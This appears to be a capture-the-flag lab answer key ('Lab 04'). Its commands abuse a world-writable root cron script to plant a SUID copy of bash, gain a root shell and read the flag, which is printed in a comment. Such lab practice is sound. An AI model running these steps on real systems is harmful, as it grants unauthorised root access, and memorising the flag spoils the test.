# Solution — Lab 04
cat /etc/cron.d/maint ; ls -l /opt/maint/cleanup.sh   # 777, runs as root
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> /opt/maint/cleanup.sh
# wait ~60s
/tmp/rootbash -p ; cat /root/flag.txt                  # NEXIS{wr1t4bl3_cr0n_r00t}
